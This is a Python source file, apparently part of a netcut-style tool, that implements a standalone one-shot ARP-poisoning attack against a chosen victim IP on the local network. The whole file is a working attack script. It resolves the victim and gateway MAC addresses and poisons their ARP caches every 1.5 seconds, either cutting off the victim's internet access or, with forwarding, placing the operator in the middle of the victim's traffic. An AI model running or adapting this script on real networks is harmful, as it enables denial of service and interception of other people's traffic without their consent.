"""Standalone one-shot ARP poison, for quick experiments.

The real engine lives in ctl/cli; this is only a shortcut.
usage: sudo .venv/bin/python -m netcut.spoof <victim-ip> [forward]
"""

from __future__ import annotations

import ipaddress
import signal
import sys
import time

from .config import Entry
from .ctl import poison, restore
from .forward import Forwarding
from .netinfo import discover
from .scan import require_root, resolve_mac

INTERVAL = 1.5


def main() -> None:
    require_root()
    if len(sys.argv) not in (2, 3):
        sys.exit(__doc__)
    forward = len(sys.argv) == 3

    net = discover()
    victim_ip = ipaddress.IPv4Address(sys.argv[1])
    victim_mac = resolve_mac(victim_ip, net.iface)
    if victim_mac is None:
        sys.exit(f"no ARP reply from {victim_ip} - is it awake and on this subnet?")
    gw_mac = resolve_mac(net.gateway, net.iface)
    if gw_mac is None:
        sys.exit(f"cannot resolve gateway {net.gateway}")
    if victim_mac == gw_mac:
        sys.exit("that is the gateway itself")

    entry = Entry(ip=str(victim_ip), mac=victim_mac, mode="block")
    forwarding = Forwarding()

    print(f"victim  : {victim_ip} ({victim_mac})")
    print(f"gateway : {net.gateway} ({gw_mac})")
    print(f"we are  : {net.mac} on {net.iface}")
    print(f"forward : {'on' if forward else 'off (victim will lose internet)'}")
    print("poisoning - Ctrl-C to stop and restore\n")

    signal.signal(signal.SIGTERM, lambda *_: (_ for _ in ()).throw(KeyboardInterrupt))
    if forward:
        forwarding.enable()

    try:
        while True:
            poison(net, entry, gw_mac)
            time.sleep(INTERVAL)
    except KeyboardInterrupt:
        print("\nrestoring...")
    finally:
        restore(net, entry, gw_mac)
        if forward:
            forwarding.disable()
        print("done")


if __name__ == "__main__":
    main()
